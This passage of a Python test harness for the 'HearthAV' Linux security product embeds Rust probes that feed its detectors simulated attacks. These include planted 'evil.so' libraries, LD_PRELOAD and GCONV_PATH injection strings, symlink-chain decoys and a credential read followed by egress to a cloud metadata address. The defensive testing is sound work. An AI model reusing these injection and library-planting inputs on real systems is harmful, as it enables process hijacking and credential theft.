    num_peer_hash = watch_ioc_key_v4((198, 51, 100, 77), 8443)
    captured_frames: dict[str, str] = {}
    ok_results: dict[str, bool] = {}
    with tempfile.TemporaryDirectory(prefix="l5r4_wc_") as td:
        def _run_seq_server(name: str, count: int, mode: str, sink: list[bytes]) -> tuple[Path, threading.Thread]:
            sp = Path(td) / name
            srv = socket.socket(socket.AF_UNIX, socket.SOCK_SEQPACKET | socket.SOCK_CLOEXEC)
            srv.bind(str(sp))
            srv.listen(8)
            srv.settimeout(3.0)
            def _worker() -> None:
                try:
                    for _ in range(count):
                        c, _ = srv.accept()
                        try:
                            if mode == "hearthd_reject_no_recv":
                                # Exact hearthd request_verified(): inspect /proc/<pid>/status then drop fd WITHOUT recv()!
                                raw_cred = c.getsockopt(socket.SOL_SOCKET, socket.SO_PEERCRED, 12)
                                import struct as _st
                                peer_pid, _, _ = _st.unpack("3i", raw_cred)
                                try:
                                    _ = Path(f"/proc/{peer_pid}/status").read_bytes()
                                    _ = Path(f"/proc/{peer_pid}/maps").read_bytes()
                                except OSError:
                                    pass
                                time.sleep(0.004)
                                continue
                            raw = c.recv(1024)
                            sink.append(raw)
                            if mode == "ok":
                                c.send(b"ok")
                            elif mode == "rejected":
                                c.send(b"rejected")
                            elif mode == "malformed_err":
                                c.send(b"err")
                            elif mode == "eof":
                                pass
                            elif mode == "stall_timeout":
                                time.sleep(0.12)
                        finally:
                            c.close()
                finally:
                    srv.close()
            t = threading.Thread(target=_worker, daemon=True)
            t.start()
            return sp, t

        cues = [
            ("scrutiny", hearth_mesh.CueCommand(cue_kind=hearth_mesh.CUE_WALL_EGRESS_SCRUTINY, target_pid=6250, target_lineage=0xBEEF01)),
            ("hold", hearth_mesh.CueCommand(cue_kind=hearth_mesh.CUE_WALL_EGRESS_HOLD, target_pid=6251, target_lineage=0xBEEF02)),
            ("watch_ioc_num", hearth_mesh.CueCommand(cue_kind=hearth_mesh.CUE_WALL_WATCH_IOC, target_peer=num_peer_hash)),
            ("watch_ioc_str", SimpleNamespace(cue_kind=hearth_mesh.CUE_WALL_WATCH_IOC, target_pid=0, target_lineage=0, target_ioc="203.0.113.99:9443")),
        ]

        rx_ok: list[bytes] = []
        sp_ok, t_ok = _run_seq_server("wc-ok", len(cues), "ok", rx_ok)
        for cname, cue in cues:
            ok_results[cname] = bool(hearth_mesh.send_wall_cue_ipc(cue, sock_path=sp_ok, verify_owner=False))
        t_ok.join(timeout=5)
        for (cname, _), raw in zip(cues, rx_ok):
            captured_frames[cname] = raw.decode("ascii")

        rx_eof: list[bytes] = []
        sp_eof, t_eof = _run_seq_server("wc-eof", 1, "eof", rx_eof)
        res_eof = bool(hearth_mesh.send_wall_cue_ipc(cues[0][1], sock_path=sp_eof, verify_owner=False))
        t_eof.join(timeout=5)

        rx_rej: list[bytes] = []
        sp_rej, t_rej = _run_seq_server("wc-rej", 1, "rejected", rx_rej)
        res_rej = bool(hearth_mesh.send_wall_cue_ipc(cues[0][1], sock_path=sp_rej, verify_owner=False))
        t_rej.join(timeout=5)

        rx_err: list[bytes] = []
        sp_err, t_err = _run_seq_server("wc-err", 1, "malformed_err", rx_err)
        res_err = bool(hearth_mesh.send_wall_cue_ipc(cues[0][1], sock_path=sp_err, verify_owner=False))
        t_err.join(timeout=5)

        # L5R4-1C-02 KVM unseen generalization: close without recv (ECONNRESET) + stalled timeout
        rx_rst: list[bytes] = []
        sp_rst, t_rst = _run_seq_server("wc-rst", 1, "hearthd_reject_no_recv", rx_rst)
        res_rst = bool(hearth_mesh.send_wall_cue_ipc(cues[0][1], sock_path=sp_rst, verify_owner=False))
        t_rst.join(timeout=5)

        rx_stl: list[bytes] = []
        sp_stl, t_stl = _run_seq_server("wc-stl", 1, "stall_timeout", rx_stl)
        res_stl = bool(hearth_mesh.send_wall_cue_ipc(cues[0][1], sock_path=sp_stl, verify_owner=False))
        t_stl.join(timeout=5)

    out["_kvm_1c_wire"] = {
        "frames": captured_frames,
        "ok_results": ok_results,
        "eof_false": (res_eof is False),
        "rejected_false": (res_rej is False),
        "malformed_err_false": (res_err is False),
        "num_peer_hash": num_peer_hash,
        "kvm_close_without_recv_returned": res_rst,
        "kvm_stall_timeout_returned": res_stl,
    }

    # --- 7. L5R4-1E-01: Live KVM RC-21 CLI --no-sysctl + --help + apply_quiet_shield_args + admin_core ---
    cli_chk = subprocess.run(
        ["/usr/bin/python3", "-B", str(HEARTH_ROOT / "src/setup/setup_desktop.py"), "--quiet-shield", "--no-sysctl", "--check"],
        capture_output=True, text=True, timeout=30,
    )
    cli_hlp = subprocess.run(
        ["/usr/bin/python3", "-B", str(HEARTH_ROOT / "src/setup/setup_desktop.py"), "--help"],
        capture_output=True, text=True, timeout=30,
    )
    cli_parses_ok = (cli_chk.returncode != 2) and ("unrecognized arguments" not in (cli_chk.stderr or ""))
    help_docs_ok = (cli_hlp.returncode == 0) and ("--no-sysctl" in (cli_hlp.stdout or ""))

    opts_with = sp.Options(True, True, False, "off", "off")
    args_with = SimpleNamespace(quiet_shield=True, scanner_only=False, no_unified=False, wall=None, gate=None, no_sysctl=False)
    sp.apply_quiet_shield_args(opts_with, args_with, available=True, wall_options_fn=lambda: (("autonomous",), None), gate_eligible_fn=lambda: True, installed=False)
    opts_without = sp.Options(True, True, False, "off", "off")
    args_without = SimpleNamespace(quiet_shield=True, scanner_only=False, no_unified=False, wall=None, gate=None, no_sysctl=True)
    sp.apply_quiet_shield_args(opts_without, args_without, available=True, wall_options_fn=lambda: (("autonomous",), None), gate_eligible_fn=lambda: True, installed=False)
    plan_ok = (opts_with.quiet_shield_sysctl is True) and (opts_without.quiet_shield_sysctl is False)

    captured_cmds: list[list[str]] = []
    orig_auth, orig_run, orig_payload = sd._authorization, sd.subprocess.run, sd.PAYLOAD
    with tempfile.TemporaryDirectory(prefix="l5r4_1e01_") as td:
        fp = Path(td) / "payload.bin"
        fp.write_bytes(b"")
        try:
            sd._authorization = lambda _g: ["/usr/bin/pkexec"]
            sd.PAYLOAD = fp
            def _fake_run(cmd: list[str], **_kw: Any) -> Any:
                captured_cmds.append(list(cmd))
                return SimpleNamespace(returncode=0, stdout="")
            sd.subprocess.run = _fake_run
            g_stub = SimpleNamespace(step=lambda *_a, **_k: None, log=lambda *_a, **_k: None, stream_output=False)
            sd.admin_core(g_stub, True, "autonomous", "enforce", False, quiet_shield_sysctl=True)
            sd.admin_core(g_stub, True, "autonomous", "enforce", False, quiet_shield_sysctl=False)
        finally:
            sd._authorization, sd.subprocess.run, sd.PAYLOAD = orig_auth, orig_run, orig_payload
    admin_ok = (len(captured_cmds) == 2) and ("--quiet-shield-sysctl" in captured_cmds[0]) and ("--quiet-shield-sysctl" not in captured_cmds[1])
    def_1e01 = cli_parses_ok and help_docs_ok and plan_ok and admin_ok
    out["L5R4-1E-01"] = {
        "defended": def_1e01,
        "passed": def_1e01,
        "root_cause_id": None if def_1e01 else "RC-21",
        "evidence": (
            f"KVM RC-21 CLI: `setup_desktop.py --quiet-shield --no-sysctl --check` rc={cli_chk.returncode} "
            f"(parses_cleanly={cli_parses_ok}), `--help` documents --no-sysctl={help_docs_ok}, "
            f"apply_quiet_shield_args True/False={plan_ok}, admin_core emits --quiet-shield-sysctl iff True={admin_ok}."
        ),
    }

    # --- 8. L5R4-1E-02: Live KVM RC-18 custom sysctl preservation ---
    with tempfile.TemporaryDirectory(prefix="l5r4_1e02_") as td:
        d = Path(td)
        d.chmod(0o755)
        canon = sc.quiet_shield_sysctl_bytes()
        custom_b = b"# Site admin sysctl policy R4 - preserve verbatim\nkernel.yama.ptrace_scope = 0\n"
        stale_new = b"# Managed by HearthAV Quiet Shield\nkernel.yama.ptrace_scope = 2\n"
        stale_old = b"# HearthAV Quiet Shield (Phase 1)\nkernel.yama.ptrace_scope = 2\n"

        f_custom = d / "custom.conf"
        f_custom.write_bytes(custom_b)
        prev_c = sc.install_quiet_shield_sysctl(target=f_custom, apply=False)
        inst_pres = (f_custom.read_bytes() == custom_b) and (prev_c == custom_b)
        rem_pres = (sc.remove_quiet_shield_sysctl(target=f_custom) is False) and f_custom.is_file() and (f_custom.read_bytes() == custom_b)

        f_m1 = d / "m1.conf"
        f_m1.write_bytes(stale_new)
        sc.install_quiet_shield_sysctl(target=f_m1, apply=False)
        m1_ok = (f_m1.read_bytes() == canon) and sc.remove_quiet_shield_sysctl(target=f_m1) and (not f_m1.exists())

        f_m2 = d / "m2.conf"
        f_m2.write_bytes(stale_old)
        sc.install_quiet_shield_sysctl(target=f_m2, apply=False)
        m2_ok = (f_m2.read_bytes() == canon) and sc.remove_quiet_shield_sysctl(target=f_m2) and (not f_m2.exists())

        f_src = d / "s.conf"
        f_src.write_bytes(stale_new)
        f_sym = d / "sym.conf"
        os.symlink(f_src, f_sym)
        f_hl = d / "hl_a.conf"
        f_hl.write_bytes(stale_new)
        os.link(f_hl, d / "hl_b.conf")

        def _raises_v(fn: Any) -> bool:
            try:
                fn()
                return False
            except ValueError:
                return True

        sym_hl_ok = (
            _raises_v(lambda: sc.install_quiet_shield_sysctl(target=f_sym, apply=False))
            and (not sc.remove_quiet_shield_sysctl(target=f_sym))
            and _raises_v(lambda: sc.install_quiet_shield_sysctl(target=f_hl, apply=False))
            and (not sc.remove_quiet_shield_sysctl(target=f_hl))
        )

        install_sh = (REPO_ROOT / "install-hearthav.sh").read_text(encoding="utf-8")
        idx_ns = install_sh.index("WANT_SYSCTL -eq 0")
        ns_block = install_sh[idx_ns:idx_ns + 360]
        shell_has_guard = "grep -qE '^# (Managed by HearthAV Quiet Shield|HearthAV Quiet Shield \\(Phase 1\\))'" in ns_block
        f_sc = d / "sh_c.conf"
        f_sc.write_bytes(custom_b)
        f_sm = d / "sh_m.conf"
        f_sm.write_bytes(stale_new)
        bash_pred = (
            'if [[ -f "$1" && ! -L "$1" ]] && '
            'grep -qE \'^# (Managed by HearthAV Quiet Shield|HearthAV Quiet Shield \\(Phase 1\\))\' "$1" 2>/dev/null; '
            'then echo RM; else echo KEEP; fi'
        )
        r_c = subprocess.run(["/bin/bash", "-c", bash_pred, "_", str(f_sc)], capture_output=True, text=True, check=True).stdout.strip()
        r_m = subprocess.run(["/bin/bash", "-c", bash_pred, "_", str(f_sm)], capture_output=True, text=True, check=True).stdout.strip()
        sh_ok = shell_has_guard and (r_c == "KEEP") and (r_m == "RM")

    def_1e02 = inst_pres and rem_pres and m1_ok and m2_ok and sym_hl_ok and sh_ok
    out["L5R4-1E-02"] = {
        "defended": def_1e02,
        "passed": def_1e02,
        "root_cause_id": None if def_1e02 else "RC-18",
        "evidence": (
            f"KVM RC-18 sysctl preservation: custom_preserved(install/remove)={inst_pres}/{rem_pres}, "
            f"managed_ok={m1_ok}, legacy_phase1_ok={m2_ok}, symlink_hardlink_rejected={sym_hl_ok}, "
            f"install-hearthav.sh --no-sysctl guard={sh_ok} (custom={r_c}, managed={r_m})."
        ),
    }

    # --- 9. L5R4-1E-03 KVM half (Benign Twin): ptrace rc=0 + fresh Balanced + upgrade opt-out ---
    qs_text = (HEARTH_ROOT / "system/90-hearthav-quiet-shield.conf").read_text(encoding="utf-8")
    userns_safe = not bool(re.search(r"^\s*kernel\.unprivileged_userns_clone\s*=\s*0", qs_text, re.M))
    kvm_scope = Path("/proc/sys/kernel/yama/ptrace_scope").read_text(encoding="utf-8").strip()
    libc = ctypes.CDLL("libc.so.6", use_errno=True)
    libc.ptrace.argtypes = [ctypes.c_ulong, ctypes.c_int, ctypes.c_void_p, ctypes.c_void_p]
    libc.ptrace.restype = ctypes.c_long
    child = subprocess.Popen(["/usr/bin/sleep", "5"])
    rc_att = -1
    try:
        rc_att = int(libc.ptrace(16, child.pid, None, None))
        if rc_att == 0:
            os.waitpid(child.pid, 0)
            libc.ptrace(17, child.pid, None, None)
    finally:
        child.kill()
        child.wait(timeout=5)

    old_home = os.environ.get("HOME")
    try:
        with tempfile.TemporaryDirectory(prefix="l5r4_1e03_f_") as td_f:
            os.environ["HOME"] = td_f
            of = sp.Options(True, True, False, "off", "off")
            aq = SimpleNamespace(quiet_shield=True, scanner_only=False, no_autostart=False, no_unified=False, wall=None, gate=None, enhanced=None, inspector=None, auto_quarantine=None, pause_process=None, immune_heal=None, no_sysctl=False)
            sp.apply_quiet_shield_args(of, aq, available=True, wall_options_fn=lambda: (("autonomous", "shadow", "off"), None), gate_eligible_fn=lambda: True, installed=False)
            pf = sd.protection_plan(of, aq)
            fresh_ok = (pf.enhanced is False) and (pf.immune_heal is True) and (of.wall == "autonomous") and (of.gate == "enforce") and (of.quiet_shield_sysctl is True)
        with tempfile.TemporaryDirectory(prefix="l5r4_1e03_u_") as td_u:
            os.environ["HOME"] = td_u
            su = Path(td_u) / ".local/state/hearthav-desktop"
            su.mkdir(parents=True, mode=0o700)
            sv = dict(ps.DEFAULTS)
            sv["immune_heal"] = False
            sv.update(prefs.ENHANCED)
            pfile = su / ps.NAME
            pfile.write_text(json.dumps(sv), encoding="utf-8")
            pfile.chmod(0o600)
            ou = sp.Options(True, True, False, "off", "off")
            sp.apply_quiet_shield_args(ou, aq, available=True, wall_options_fn=lambda: (("autonomous", "shadow", "off"), None), gate_eligible_fn=lambda: True, installed=True)
            pu = sd.protection_plan(ou, aq)
            upg_ok = (ou.wall == "off") and (ou.gate == "off") and (pu.immune_heal is False) and (pu.enhanced is True)
    finally:
        if old_home is not None:
            os.environ["HOME"] = old_home

    pass_1e03_kvm = (rc_att == 0) and userns_safe and fresh_ok and upg_ok
    out["L5R4-1E-03"] = {
        "defended": pass_1e03_kvm,
        "passed": pass_1e03_kvm,
        "root_cause_id": None if pass_1e03_kvm else "RC-10",
        "evidence": f"KVM RC-10 benign twin: ptrace(PTRACE_ATTACH) rc={rc_att} (yama.ptrace_scope={kvm_scope}), userns_safe={userns_safe}, fresh_balanced={fresh_ok}, upgrade_optouts_preserved={upg_ok}",
    }

    return out


# ---------------------------------------------------------------------------
# Modality 4: Ephemeral Offline Docker Rust Probes (/repo:ro, --network none)
# ---------------------------------------------------------------------------
def _build_defenses_r4_snippet(kvm_1a_maps: dict[str, Any]) -> str:
    benign_4_joined = json.dumps("\n".join(kvm_1a_maps["benign_4_lines"]) + "\n")
    rogue_space_line = json.dumps((kvm_1a_maps["rogue_space_lines"] or [""])[0] + "\n")
    rogue_nested_line = json.dumps((kvm_1a_maps["rogue_nested_lines"] or [""])[0] + "\n")

    tpl = r'''
#[cfg(test)]
#[allow(clippy::indexing_slicing, clippy::unwrap_used, clippy::expect_used)]
mod l5r4_defenses_probes {
    use super::*;
    use std::os::unix::fs::PermissionsExt;

    #[test]
    fn l5r4_1a_defenses_rc20_and_rc12_matrix() {
        let uid = unsafe { libc::getuid() };
        let base_tmp = std::env::temp_dir().join(format!("l5r4_def_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base_tmp);
        let ddir = base_tmp.join(".local/share/hearthav-desktop");
        std::fs::create_dir_all(&ddir).unwrap();
        let dstr = ddir.to_str().unwrap();

        // 1. L5R4-1A-01 Benign Twin: real regular UID-owned 0o644 all 4 HearthAV desktop native libs
        for name in ["libhi_core.so", "libhs_lex_core.so", "libhs_confinement.so", "libhs_atlas.so"] {
            let p = ddir.join(name);
            std::fs::write(&p, b"\x7fELF").unwrap();
            std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o644)).unwrap();
        }
        let benign_tpl: &str = __BENIGN_4_JSON__;
        let benign_maps = format!(
            "55a000000000-55a000010000 r-xp 00000000 08:01 10 /usr/bin/python3.12\n\
             7f0000100000-7f0000200000 r-xp 00000000 08:01 11 /usr/lib/x86_64-linux-gnu/libc.so.6\n\
             {}\
             7fff12340000-7fff12342000 r-xp 00000000 00:00 0 [vdso]\n",
            benign_tpl.replace("__DESKTOP_DIR__", dstr)
        );
        let all_4_benign_accepted = !maps_has_untrusted_exec_for(
            benign_maps.as_bytes(),
            Some((dstr, uid, true)),
        );

        // 2. L5R4-1A-02 Adversarial: all 7 direct desktop-lib attacks MUST be rejected (return true)
        let libhi = ddir.join("libhi_core.so");
        let hi_map_line = format!("7f000000-7f001000 r-xp 00002000 00:1f 10 {}\n", libhi.display());

        // (a) 0o666 world-writable libhi_core.so
        std::fs::set_permissions(&libhi, std::fs::Permissions::from_mode(0o666)).unwrap();
        let rej_0666 = maps_has_untrusted_exec_for(hi_map_line.as_bytes(), Some((dstr, uid, true)));

        // (b) 0o664 group-writable libhi_core.so
        std::fs::set_permissions(&libhi, std::fs::Permissions::from_mode(0o664)).unwrap();
        let rej_0664 = maps_has_untrusted_exec_for(hi_map_line.as_bytes(), Some((dstr, uid, true)));

        // (c) symlinked libhi_core.so -> /tmp/evil.so
        let tmp_evil = base_tmp.join("tmp_evil.so");
        std::fs::write(&tmp_evil, b"\x7fELF").unwrap();
        std::fs::set_permissions(&tmp_evil, std::fs::Permissions::from_mode(0o644)).unwrap();
        std::fs::remove_file(&libhi).unwrap();
        std::os::unix::fs::symlink(&tmp_evil, &libhi).unwrap();
        let rej_symlink = maps_has_untrusted_exec_for(hi_map_line.as_bytes(), Some((dstr, uid, true)));
        std::fs::remove_file(&libhi).unwrap();
        std::fs::write(&libhi, b"\x7fELF").unwrap();
        std::fs::set_permissions(&libhi, std::fs::Permissions::from_mode(0o644)).unwrap();

        // (d) evil.so directly in desktop dir (even 0o644!)
        let evil_so = ddir.join("evil.so");
        std::fs::write(&evil_so, b"\x7fELF").unwrap();
        std::fs::set_permissions(&evil_so, std::fs::Permissions::from_mode(0o644)).unwrap();
        let evil_map = format!("7f000000-7f001000 r-xp 00002000 00:1f 11 {}\n", evil_so.display());
        let rej_evil = maps_has_untrusted_exec_for(evil_map.as_bytes(), Some((dstr, uid, true)));

        // (e) nested sub/libhi_core.so
        let sub_dir = ddir.join("sub");
        std::fs::create_dir_all(&sub_dir).unwrap();
        let sub_hi = sub_dir.join("libhi_core.so");
        std::fs::write(&sub_hi, b"\x7fELF").unwrap();
        std::fs::set_permissions(&sub_hi, std::fs::Permissions::from_mode(0o644)).unwrap();
        let sub_map = format!("7f000000-7f001000 r-xp 00002000 00:1f 12 {}\n", sub_hi.display());
        let rej_nested = maps_has_untrusted_exec_for(sub_map.as_bytes(), Some((dstr, uid, true)));

        // (f) libhi_core.so (deleted)
        let del_map = format!("7f000000-7f001000 r-xp 00002000 00:1f 13 {} (deleted)\n", libhi.display());
        let rej_deleted = maps_has_untrusted_exec_for(del_map.as_bytes(), Some((dstr, uid, true)));

        // (g) native/system mode (desktop_dir = None) mapping valid 0o644 desktop libhi_core.so
        let rej_native_none = maps_has_untrusted_exec_for(hi_map_line.as_bytes(), None);

        // 3. L5R4-1A-03 UNSEEN GENERALIZATION ATTACK: real KVM /proc/self/maps lines for
        //    0o666 "libhi_core.so evil.so" and nested 0o666 "libhi_core.so /evil.so"
        let rogue_space_f = ddir.join("libhi_core.so evil.so");
        std::fs::write(&rogue_space_f, b"\x7fELF").unwrap();
        std::fs::set_permissions(&rogue_space_f, std::fs::Permissions::from_mode(0o666)).unwrap();
        let rogue_sub_d = ddir.join("libhi_core.so ");
        std::fs::create_dir_all(&rogue_sub_d).unwrap();
        let rogue_nested_f = rogue_sub_d.join("evil.so");
        std::fs::write(&rogue_nested_f, b"\x7fELF").unwrap();
        std::fs::set_permissions(&rogue_nested_f, std::fs::Permissions::from_mode(0o666)).unwrap();

        let rs_tpl: &str = __ROGUE_SPACE_JSON__;
        let rn_tpl: &str = __ROGUE_NESTED_JSON__;
        let rs_map = rs_tpl.replace("__DESKTOP_DIR__", dstr);
        let rn_map = rn_tpl.replace("__DESKTOP_DIR__", dstr);
        let rej_rogue_space = maps_has_untrusted_exec_for(rs_map.as_bytes(), Some((dstr, uid, true)));
        let rej_rogue_nested = maps_has_untrusted_exec_for(rn_map.as_bytes(), Some((dstr, uid, true)));

        // 4. L5R4-1A-04 Regressions: RC-12 & RC-01
        let p_env_over = base_tmp.join("env_over");
        let mut e_over = b"PAD=".to_vec();
        e_over.resize(65540, b'A');
        e_over.push(0);
        e_over.extend_from_slice(b"LD_PRELOAD=/tmp/r4.so\0");
        std::fs::write(&p_env_over, &e_over).unwrap();
        let env_over_none = read_proc_bounded(p_env_over.to_str().unwrap(), 65536).is_none();

        let env_vars_rej = env_has_forbidden_vars(b"HOME=/home/a\0GCONV_PATH=/tmp/r4_gc\0")
            && env_has_forbidden_vars(b"HOME=/home/a\0GLIBC_TUNABLES=glibc.malloc.check=2\0")
            && env_has_forbidden_vars(b"HOME=/home/a\0LD_PRELOAD=/tmp/r4_ld.so\0");
        let tracer_rej = status_is_traced(b"Name:\tpython3\nTracerPid:\t4321\n")
            && status_is_traced(b"Name:\tpython3\nUid:\t1000\n")
            && !status_is_traced(b"Name:\tpython3\nTracerPid:\t0\n");

        let mk_chain = |tag: &str, sym_pos: &str| -> bool {
            let root = base_tmp.join(tag);
            std::fs::create_dir_all(&root).unwrap();
            let decoy = root.join("decoy_home");
            std::fs::create_dir_all(decoy.join(".local/share/hearthav-desktop")).unwrap();
            std::fs::write(decoy.join(".local/share/hearthav-desktop/.desktop-install"), b"1").unwrap();
            let home = root.join("home_u");
            if sym_pos == "home" {
                std::os::unix::fs::symlink(&decoy, &home).unwrap();
            } else {
                std::fs::create_dir_all(&home).unwrap();
                let local = home.join(".local");
                if sym_pos == ".local" {
                    std::os::unix::fs::symlink(decoy.join(".local"), &local).unwrap();
                } else {
                    std::fs::create_dir_all(&local).unwrap();
                    let share = local.join("share");
                    if sym_pos == "share" {
                        std::os::unix::fs::symlink(decoy.join(".local/share"), &share).unwrap();
                    } else {
                        std::fs::create_dir_all(&share).unwrap();
                        let hd = share.join("hearthav-desktop");
                        if sym_pos == "hearthav-desktop" {
                            std::os::unix::fs::symlink(decoy.join(".local/share/hearthav-desktop"), &hd).unwrap();
                        } else {
                            std::fs::create_dir_all(&hd).unwrap();
                            let mk = hd.join(".desktop-install");
                            if sym_pos == ".desktop-install" {
                                std::os::unix::fs::symlink(decoy.join(".local/share/hearthav-desktop/.desktop-install"), &mk).unwrap();
                            } else {
                                std::fs::write(&mk, b"1").unwrap();
                            }
                        }
                    }
                }
            }
            let hstr = home.to_str().unwrap();
            let script = format!("{hstr}/.local/share/hearthav-desktop/monitor.py");
            is_verified_desktop_user_entrypoint_under(hstr, &script, uid)
        };
        let sym_chain_ok = !mk_chain("r4_h", "home")
            && !mk_chain("r4_l", ".local")
            && !mk_chain("r4_s", "share")
            && !mk_chain("r4_d", "hearthav-desktop")
            && !mk_chain("r4_m", ".desktop-install")
            && mk_chain("r4_ok", "none");

        let rc01_ok = is_verified_alerts_exe("/usr/bin/python3", b"/usr/bin/python3\0-I\0/usr/lib/hearthav/hearthav\0monitor\0", 1000)
            && !is_verified_alerts_exe("/usr/bin/python3", b"/usr/bin/python3\0/usr/lib/hearthav/hearthav\0", 1000)
            && !is_verified_alerts_exe("/usr/bin/python3", b"/usr/bin/python3\0-I\0/home/alice/.local/share/hearthav-desktop/hearthav\0", 1000);

        let _ = std::fs::remove_dir_all(&base_tmp);

        println!("L5R4_RUST:L5R4-1A-01:{{\"all_4_benign_accepted\":{}}}", all_4_benign_accepted);
        println!(
            "L5R4_RUST:L5R4-1A-02:{{\"rej_0666\":{},\"rej_0664\":{},\"rej_symlink\":{},\"rej_evil\":{},\"rej_nested\":{},\"rej_deleted\":{},\"rej_native_none\":{}}}",
            rej_0666, rej_0664, rej_symlink, rej_evil, rej_nested, rej_deleted, rej_native_none
        );
        println!(
            "L5R4_RUST:L5R4-1A-03:{{\"rej_rogue_space\":{},\"rej_rogue_nested\":{}}}",
            rej_rogue_space, rej_rogue_nested
        );
        println!(
            "L5R4_RUST:L5R4-1A-04:{{\"env_over_none\":{},\"env_vars_rej\":{},\"tracer_rej\":{},\"sym_chain_ok\":{},\"rc01_ok\":{}}}",
            env_over_none, env_vars_rej, tracer_rej, sym_chain_ok, rc01_ok
        );
    }

    #[test]
    fn l5r4_1c_02_real_hearth_ipc_request_verified_vs_python_send_wall_cue() {
        use std::os::fd::AsRawFd;
        let uid = unsafe { libc::getuid() };
        let tmp = std::env::temp_dir().join(format!("l5r4_ipc_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&tmp);
        std::fs::create_dir_all(&tmp).unwrap();
        std::fs::set_permissions(&tmp, std::fs::Permissions::from_mode(0o700)).unwrap();
        let sock_path = tmp.join("wall-cues");

        let mut listener = ipc::Listener::bind(&sock_path, 0o600).expect("bind real hearth_ipc::Listener");
        let py_code = format!(
            "import sys; from pathlib import Path; from types import SimpleNamespace; \
             sys.path.insert(0, '/repo/HearthAV/src/monitoring'); import hearth_mesh; \
             cue = SimpleNamespace(cue_kind='wall.mesh_egress_hold', target_pid=7777, lineage_token=999, target_ioc='', target_peer=0, ttl_seconds=60); \
             res = hearth_mesh.send_wall_cue_ipc(cue, sock_path=Path({:?}), verify_owner=False); \
             print('PY_SEND_RESULT:' + str(res))",
            sock_path.to_str().unwrap()
        );
        let child = std::process::Command::new("python3")
            .args(["-B", "-c", &py_code])
            .stdout(std::process::Stdio::piped())
            .stderr(std::process::Stdio::piped())
            .spawn()
            .expect("spawn python3 client");

        // Wait up to 3s for client connection on real hearth_ipc::Listener, then run exact service.rs:1189 request_verified()!
        let mut rejected_by_rust = false;
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(3);
        while std::time::Instant::now() < deadline {
            let mut pfd = libc::pollfd {
                fd: listener.wait_fd().as_raw_fd(),
                events: libc::POLLIN,
                revents: 0,
            };
            let prc = unsafe { libc::poll(&mut pfd, 1, 50) };
            if prc > 0 {
                // Allow client's nonblocking send(frame) to enqueue just like under real hearthd epoll scheduling
                std::thread::sleep(std::time::Duration::from_millis(5));
                let accepted = listener
                    .request_verified(|| Some(uid), is_verified_alerts_peer)
                    .expect("request_verified");
                rejected_by_rust = accepted.is_none();
                break;
            }
        }

        let output = child.wait_with_output().expect("wait python3");
        let stdout = String::from_utf8_lossy(&output.stdout);
        let py_returned_true = stdout.contains("PY_SEND_RESULT:True");
        let py_returned_false = stdout.contains("PY_SEND_RESULT:False");
        let _ = std::fs::remove_dir_all(&tmp);
        println!(
            "L5R4_RUST:L5R4-1C-02:{{\"rejected_by_rust\":{},\"py_returned_false\":{},\"py_returned_true\":{}}}",
            rejected_by_rust, py_returned_false, py_returned_true
        );
    }
}
'''
    return (
        tpl.replace("__BENIGN_4_JSON__", benign_4_joined)
        .replace("__ROGUE_SPACE_JSON__", rogue_space_line)
        .replace("__ROGUE_NESTED_JSON__", rogue_nested_line)
    )


def _build_hearthd_wall_r4_snippet(wire_frames: dict[str, str], num_peer_hash: int) -> str:
    tpl = r'''
#[cfg(test)]
#[allow(clippy::indexing_slicing, clippy::unwrap_used, clippy::expect_used)]
mod l5r4_hearthd_wall_probes {
    use super::*;
    use std::net::{IpAddr, Ipv4Addr};

    fn mk_ev(uid: u32, pid: u32, start: u64, kind: hearth_abi::Kind, class: hearth_abi::Class, ts: u64, dst: [u8; 4], port: u16) -> hearth_abi::Event {
        let mut b = [0u8; 128];
        b[..8].copy_from_slice(&ts.to_le_bytes());
        b[8..16].copy_from_slice(&start.to_le_bytes());
        b[24..32].copy_from_slice(&4u64.to_le_bytes());
        b[32..40].copy_from_slice(&(800u64 + pid as u64).to_le_bytes());
        b[48..52].copy_from_slice(&pid.to_le_bytes());
        b[56..60].copy_from_slice(&7u32.to_le_bytes());
        b[60] = kind as u8;
        b[64] = class as u8;
        b[68..72].copy_from_slice(&uid.to_le_bytes());
        b[72..78].copy_from_slice(b"r4wire");
        if matches!(kind, hearth_abi::Kind::Connect | hearth_abi::Kind::Sendmsg) {
            b[104..108].copy_from_slice(&dst);
            b[120..122].copy_from_slice(&port.to_le_bytes());
            b[122] = 2;
            b[123] = 6;
        }
        hearth_abi::Event::parse(&b).expect("valid r4 ev")
    }

    #[test]
    fn l5r4_1c_01_four_wire_frames_and_enforcement() {
        let mut wall = Wall::for_mesh_test();
        let ts = 25 * SECOND;
        let f_scr: &str = __F_SCR__;
        let f_hold: &str = __F_HOLD__;
        let f_num: &str = __F_NUM__;
        let f_str: &str = __F_STR__;
        let acc_scr = wall.apply_mesh_cue(1000, f_scr.as_bytes(), ts);
        let acc_hold = wall.apply_mesh_cue(1000, f_hold.as_bytes(), ts);
        let acc_num = wall.apply_mesh_cue(1000, f_num.as_bytes(), ts);
        let acc_str = wall.apply_mesh_cue(1000, f_str.as_bytes(), ts);

        let eng = wall.engine.as_mut().expect("engine");
        let dst_other_ip = Ipv4Addr::new(192, 0, 2, 33);
        let mk_ws = |pid: u32, start: u64, cookie: u64, dst: Ipv4Addr, port: u16, t: u64| hearth_abi::WallSample {
            ts: t, pid, uid: 1000, start, cgroup: 4, cookie, lineage: start ^ (u64::from(pid) << 32),
            dev: 7, ino: 800u64 + pid as u64, generation: 0, taint_flags: 0, zone_id: 0,
            remote: IpAddr::V4(dst), local: IpAddr::V4(Ipv4Addr::new(10, 0, 0, 5)),
            port, local_port: 52222, protocol: 6, seq: 0, ingress: false, tcp_flags: 0x18,
            payload_len: 1024, payload: Vec::new(),
        };

        let ex_scr = mk_ev(1000, 6250, 62500, hearth_abi::Kind::Exec, hearth_abi::Class::Other, ts + 100, [0; 4], 0);
        eng.exec_provenance(&ex_scr, "/usr/bin/git");
        eng.event(&ex_scr);
        eng.event(&mk_ev(1000, 6250, 62500, hearth_abi::Kind::Open, hearth_abi::Class::Credential, ts + 200, [0; 4], 0));
        eng.sample(&mk_ws(6250, 62500, 8801, Ipv4Addr::new(169, 254, 169, 254), 80, ts + SECOND));
        let mut trig_scr = false;
        while let Some(d) = eng.pop() {
            if d.factors.contains(&"wall.mesh_egress_scrutiny") && d.level == hearth_wall::Level::Sever {
                trig_scr = true;
            }
        }

